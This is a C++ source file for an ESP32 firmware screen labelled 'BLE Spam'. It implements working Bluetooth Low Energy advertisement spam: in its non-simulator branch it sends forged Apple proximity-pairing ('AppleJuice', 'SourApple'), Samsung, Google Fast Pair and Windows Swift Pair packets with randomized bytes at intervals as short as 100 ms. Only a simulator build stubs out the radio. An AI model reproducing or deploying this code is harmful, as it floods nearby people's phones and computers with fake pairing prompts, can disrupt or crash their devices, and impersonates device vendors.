#include "BleBeaconActivity.h"

#include "../Shelf.h"
#include "DevMode.h"
#include "components/GermanText.h"

#ifndef SIMULATOR
#include <BLEDevice.h>
#include <esp_random.h>
#else
#include <cstdio>
#include <cstdlib>

#include "platform/sim_biscuit_ble.h"
#endif
#include <GfxRenderer.h>
#include <Logging.h>

#include "../util/RadioManager.h"
#include "MappedInputManager.h"
#include "components/UITheme.h"
#include "fontIds.h"

constexpr const char* BleBeaconActivity::MODE_NAMES[];

#ifdef SIMULATOR
static void beaconSimTrace(const char* event, unsigned count, int mode) {
  const char* enabled = std::getenv("CROSSPLAY_SIM_BLE_TRACE");
  if (enabled && enabled[0] == '1' && enabled[1] == '\0')
    std::fprintf(stderr, "[BISCUIT_SIM] BLE_BEACON:%s:%u:%d\n", event, count, mode);
}
#endif

// Apple device type bytes (little-endian)
static const uint8_t APPLE_DEVICE_TYPES[][2] = {
    {0x20, 0x02},  // AirPods
    {0x20, 0x0E},  // AirPods Pro
    {0x20, 0x0A},  // AirPods Max
    {0x20, 0x13},  // AirPods Gen3
    {0x25, 0x02},  // AppleTV
};
static constexpr int APPLE_DEVICE_COUNT = 5;

// Google Fast Pair model IDs
static const uint32_t GOOGLE_MODEL_IDS[] = {
    0x000047,  // Google device
    0x00B727,  // Pixel Buds A
    0xCD8256,  // Pixel Buds Pro
    0x0000F0,  // Bose QC35
};
static constexpr int GOOGLE_MODEL_COUNT = 4;

void BleBeaconActivity::onEnter() {
  devmode::pause();
  Activity::onEnter();
  RADIO.ensureBle();

  state = MODE_SELECT;
  modeIndex = 0;
  packetsSent = 0;
  startTime = 0;
  lastCycleTime = 0;
  deviceTypeIndex = 0;
  platformIndex = 0;
  pAdvertising = nullptr;

  requestUpdate();
}

void BleBeaconActivity::onExit() {
  stopSpam();
  RADIO.shutdown();
#ifdef SIMULATOR
  beaconSimTrace(RADIO.getState() == RadioManager::RadioState::OFF ? "radio-off" : "radio-leak", packetsSent,
                 activeMode);
#endif
  Activity::onExit();
  devmode::resume();
}

void BleBeaconActivity::startSpam(SpamMode mode) {
  activeMode = mode;
  state = SPAMMING;
  packetsSent = 0;
  startTime = millis();
  lastCycleTime = 0;
  deviceTypeIndex = 0;
  platformIndex = 0;

#ifndef SIMULATOR
  pAdvertising = BLEDevice::getAdvertising();
  pAdvertising->stop();
#else
  beaconSimTrace("start", 0, activeMode);
#endif
  requestUpdate();
}

void BleBeaconActivity::stopSpam() {
#ifndef SIMULATOR
  if (pAdvertising) {
    pAdvertising->stop();
    pAdvertising = nullptr;
  }
#else
  if (state == SPAMMING) beaconSimTrace("stop", packetsSent, activeMode);
#endif
  state = MODE_SELECT;
}

#ifndef SIMULATOR
void BleBeaconActivity::randomizeBleAddress() {
  uint8_t addr[6];
  for (int i = 0; i < 6; i++) {
    addr[i] = esp_random() & 0xFF;
  }
  // Set top two bits for random static address
  addr[0] |= 0xC0;
  // Note: ESP32 BLE Arduino library doesn't expose direct addr setting
  // The random data is embedded in the advertisement payload instead
}

void BleBeaconActivity::sendAppleJuicePacket() {
  if (!pAdvertising) return;

  pAdvertising->stop();

  BLEAdvertisementData advData;
  // Apple manufacturer data: company ID 0x004C + proximity pairing prefix + device type
  uint8_t data[] = {0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12,
                    0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
  // Set device type
  data[3] = APPLE_DEVICE_TYPES[deviceTypeIndex][0];
  data[4] = APPLE_DEVICE_TYPES[deviceTypeIndex][1];

  std::string mfData;
  // Apple company ID (little-endian): 0x004C
  mfData += (char)0x4C;
  mfData += (char)0x00;
  mfData.append(reinterpret_cast<char*>(data), sizeof(data));

  advData.setManufacturerData(String(mfData.data(), mfData.size()));
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  packetsSent++;
  deviceTypeIndex = (deviceTypeIndex + 1) % APPLE_DEVICE_COUNT;
}

void BleBeaconActivity::sendSourApplePacket() {
  if (!pAdvertising) return;

  pAdvertising->stop();
  randomizeBleAddress();

  BLEAdvertisementData advData;
  uint8_t data[] = {0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12,
                    0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
  data[3] = APPLE_DEVICE_TYPES[deviceTypeIndex][0];
  data[4] = APPLE_DEVICE_TYPES[deviceTypeIndex][1];
  // Randomize some bytes
  for (int i = 5; i < 25; i++) {
    data[i] = esp_random() & 0xFF;
  }

  std::string mfData;
  mfData += (char)0x4C;
  mfData += (char)0x00;
  mfData.append(reinterpret_cast<char*>(data), sizeof(data));

  advData.setManufacturerData(String(mfData.data(), mfData.size()));
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  packetsSent++;
  deviceTypeIndex = (deviceTypeIndex + 1) % APPLE_DEVICE_COUNT;
}

void BleBeaconActivity::sendSamsungPacket() {
  if (!pAdvertising) return;

  pAdvertising->stop();

  BLEAdvertisementData advData;
  // Samsung company ID 0x0075, Galaxy Buds format
  uint8_t data[] = {0x42, 0x09, 0x01, 0x02, 0x05, 0x01, 0x00, 0x05, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
  // Randomize some payload bytes
  for (int i = 8; i < 16; i++) {
    data[i] = esp_random() & 0xFF;
  }

  std::string mfData;
  mfData += (char)0x75;
  mfData += (char)0x00;
  mfData.append(reinterpret_cast<char*>(data), sizeof(data));

  advData.setManufacturerData(String(mfData.data(), mfData.size()));
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  packetsSent++;
}

void BleBeaconActivity::sendGoogleFastPairPacket() {
  if (!pAdvertising) return;

  pAdvertising->stop();

  BLEAdvertisementData advData;
  // Google Fast Pair service data with UUID 0xFE2C
  uint32_t modelId = GOOGLE_MODEL_IDS[deviceTypeIndex % GOOGLE_MODEL_COUNT];
  uint8_t svcData[] = {
      0x2C, 0xFE, (uint8_t)((modelId >> 16) & 0xFF), (uint8_t)((modelId >> 8) & 0xFF), (uint8_t)(modelId & 0xFF), 0x00};

  std::string serviceData;
  serviceData.append(reinterpret_cast<char*>(svcData), sizeof(svcData));
  advData.setServiceData(BLEUUID((uint16_t)0xFE2C), String(serviceData.data(), serviceData.size()));

  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  packetsSent++;
  deviceTypeIndex = (deviceTypeIndex + 1) % GOOGLE_MODEL_COUNT;
}

void BleBeaconActivity::sendWindowsSwiftPairPacket() {
  if (!pAdvertising) return;

  pAdvertising->stop();

  BLEAdvertisementData advData;
  // Microsoft company ID 0x0006, SwiftPair beacon
  uint8_t data[] = {0x03, 0x01, 0x06, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
  // Randomize some bytes for variation
  for (int i = 4; i < 9; i++) {
    data[i] = esp_random() & 0xFF;
  }

  std::string mfData;
  mfData += (char)0x06;
  mfData += (char)0x00;
  mfData.append(reinterpret_cast<char*>(data), sizeof(data));

  advData.setManufacturerData(String(mfData.data(), mfData.size()));
  pAdvertising->setAdvertisementData(advData);
  pAdvertising->start();

  packetsSent++;
}

#else
// Exercise the real app's selection, cadence, cycling and display, but never
// generate a BLE radio frame (nor real brand-impersonating advertisements).
void BleBeaconActivity::randomizeBleAddress() {}
void BleBeaconActivity::sendAppleJuicePacket() {
  auto frame = biscuit_sim::blePreview(0, packetsSent++);
  beaconSimTrace("adv", packetsSent, frame.family);
  deviceTypeIndex = (deviceTypeIndex + 1) % APPLE_DEVICE_COUNT;
}
void BleBeaconActivity::sendSourApplePacket() {
  auto frame = biscuit_sim::blePreview(1, packetsSent++);
  beaconSimTrace("adv", packetsSent, frame.family);
  deviceTypeIndex = (deviceTypeIndex + 1) % APPLE_DEVICE_COUNT;
}
void BleBeaconActivity::sendSamsungPacket() {
  auto frame = biscuit_sim::blePreview(2, packetsSent++);
  beaconSimTrace("adv", packetsSent, frame.family);
}
void BleBeaconActivity::sendGoogleFastPairPacket() {
  auto frame = biscuit_sim::blePreview(3, packetsSent++);
  beaconSimTrace("adv", packetsSent, frame.family);
  deviceTypeIndex = (deviceTypeIndex + 1) % GOOGLE_MODEL_COUNT;
}
void BleBeaconActivity::sendWindowsSwiftPairPacket() {
  auto frame = biscuit_sim::blePreview(4, packetsSent++);
  beaconSimTrace("adv", packetsSent, frame.family);
}
#endif

void BleBeaconActivity::cycleSpamAll() {
  switch (platformIndex) {
    case 0:
      sendAppleJuicePacket();
      break;
    case 1:
      sendSamsungPacket();
      break;
    case 2:
      sendGoogleFastPairPacket();
      break;
    case 3:
      sendWindowsSwiftPairPacket();
      break;
  }
  platformIndex = (platformIndex + 1) % 4;
}

void BleBeaconActivity::loop() {
  if (state == MODE_SELECT) {
    if (mappedInput.wasPressed(MappedInputManager::Button::Back)) {
      shelf::leave(renderer, mappedInput);
      return;
    }

    if (mappedInput.wasPressed(MappedInputManager::Button::Confirm)) {
      if (modeIndex == STOP) {
        shelf::leave(renderer, mappedInput);
        return;
      }
      startSpam(static_cast<SpamMode>(modeIndex));
      return;
    }

    buttonNavigator.onNext([this] {
      modeIndex = ButtonNavigator::nextIndex(modeIndex, MODE_COUNT);
      requestUpdate();
    });
    buttonNavigator.onPrevious([this] {
      modeIndex = ButtonNavigator::previousIndex(modeIndex, MODE_COUNT);
      requestUpdate();
    });

    {
      int tx_ = 0, ty_ = 0;
      if (mappedInput.wasScreenTapped(tx_, ty_)) {
        const int btn = GUI.tappedAlwaysHintButton(tx_, ty_, renderer);
        if (btn == 1) {
          shelf::leave(renderer, mappedInput);
          return;
        }
        if (btn == 2) {
          if (modeIndex == STOP) {
            shelf::leave(renderer, mappedInput);
            return;
          }
          startSpam(static_cast<SpamMode>(modeIndex));
          return;
        }
        int touchRow = -1;
        const auto& m = UITheme::getInstance().getMetrics();
        const int contentTop = m.topPadding + m.headerHeight + m.verticalSpacing;
        const int rowStep = GUI.getListRowStep(false);
        const auto rt = mappedInput.rowTouch(touchRow, contentTop, rowStep, MODE_COUNT, 0, renderer.getScreenWidth(),
                                             m.listRowHeight);
        if (rt == MappedInputManager::RowTouch::Tap && touchRow >= 0 && touchRow < MODE_COUNT) {
          mappedInput.tapConfirms();
          modeIndex = touchRow;
          requestUpdate();
        }
      }
    }
    return;
  }

  // SPAMMING state
  if (mappedInput.wasPressed(MappedInputManager::Button::Back)) {
    stopSpam();
    requestUpdate();
    return;
  }
  {
    int tx_ = 0, ty_ = 0;
    if (mappedInput.wasScreenTapped(tx_, ty_)) {
      if (GUI.tappedAlwaysHintButton(tx_, ty_, renderer) == 1) {
        stopSpam();
        requestUpdate();
        return;
      }
    }
  }

  unsigned long now = millis();
  unsigned long interval = 0;

  switch (activeMode) {
    case APPLE_APPLEJUICE:
      interval = 2000;
      break;
    case APPLE_SOURAPPLE:
      interval = 100;
      break;
    case SAMSUNG:
      interval = 1000;
      break;
    case GOOGLE_FAST_PAIR:
      interval = 1000;
      break;
    case WINDOWS_SWIFTPAIR:
      interval = 1000;
      break;
    case SPAM_ALL:
      interval = 3000;
      break;
    default:
      break;
  }

  if (now - lastCycleTime >= interval) {
    lastCycleTime = now;

    switch (activeMode) {
      case APPLE_APPLEJUICE:
        sendAppleJuicePacket();
        break;
      case APPLE_SOURAPPLE:
        sendSourApplePacket();
        break;
      case SAMSUNG:
        sendSamsungPacket();
        break;
      case GOOGLE_FAST_PAIR:
        sendGoogleFastPairPacket();
        break;
      case WINDOWS_SWIFTPAIR:
        sendWindowsSwiftPairPacket();
        break;
      case SPAM_ALL:
        cycleSpamAll();
        break;
      default:
        break;
    }

    requestUpdate();
  }
}

void BleBeaconActivity::render(RenderLock&&) {
  renderer.clearScreen();

  const auto& metrics = UITheme::getInstance().getMetrics();
  const auto pageWidth = renderer.getScreenWidth();
  const auto pageHeight = renderer.getScreenHeight();

  GUI.drawHeader(renderer, Rect{0, metrics.topPadding, pageWidth, metrics.headerHeight}, "BLE Spam");
#ifdef SIMULATOR
  renderer.drawCenteredText(SMALL_FONT_ID, renderer.getScreenHeight() - 60, uiText("OFFLINE SIMULATION - NO RADIO"));
#endif

  if (state == MODE_SELECT) {
    const int contentTop = metrics.topPadding + metrics.headerHeight + metrics.verticalSpacing;
    const int contentHeight = pageHeight - contentTop - metrics.buttonHintsHeight - metrics.verticalSpacing;

    GUI.drawList(renderer, Rect{0, contentTop, pageWidth, contentHeight}, MODE_COUNT, modeIndex,
                 [](int index) { return std::string(MODE_NAMES[index]); });

    const auto labels = mappedInput.mapLabels("Back", "Select", "^", "v");
    GUI.drawButtonHintsAlways(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
  } else {
    // SPAMMING display
    const int centerY = pageHeight / 2 - 40;

    // Active mode name (large)
    const char* modeName = (activeMode < MODE_COUNT) ? MODE_NAMES[activeMode] : "Unknown";
    renderer.drawCenteredText(UI_12_FONT_ID, centerY, modeName, true, EpdFontFamily::BOLD);

    // Packets sent counter
    char buf[64];
    snprintf(buf, sizeof(buf), "Packets: %lu", (unsigned long)packetsSent);
    renderer.drawCenteredText(UI_10_FONT_ID, centerY + 35, buf);

    // Elapsed time
    unsigned long elapsed = (millis() - startTime) / 1000;
    snprintf(buf, sizeof(buf), "Time: %lum %lus", elapsed / 60, elapsed % 60);
    renderer.drawCenteredText(UI_10_FONT_ID, centerY + 60, buf);

    const auto labels = mappedInput.mapLabels("Stop", "", "", "");
    GUI.drawButtonHintsAlways(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
  }

  renderer.displayBuffer();
}
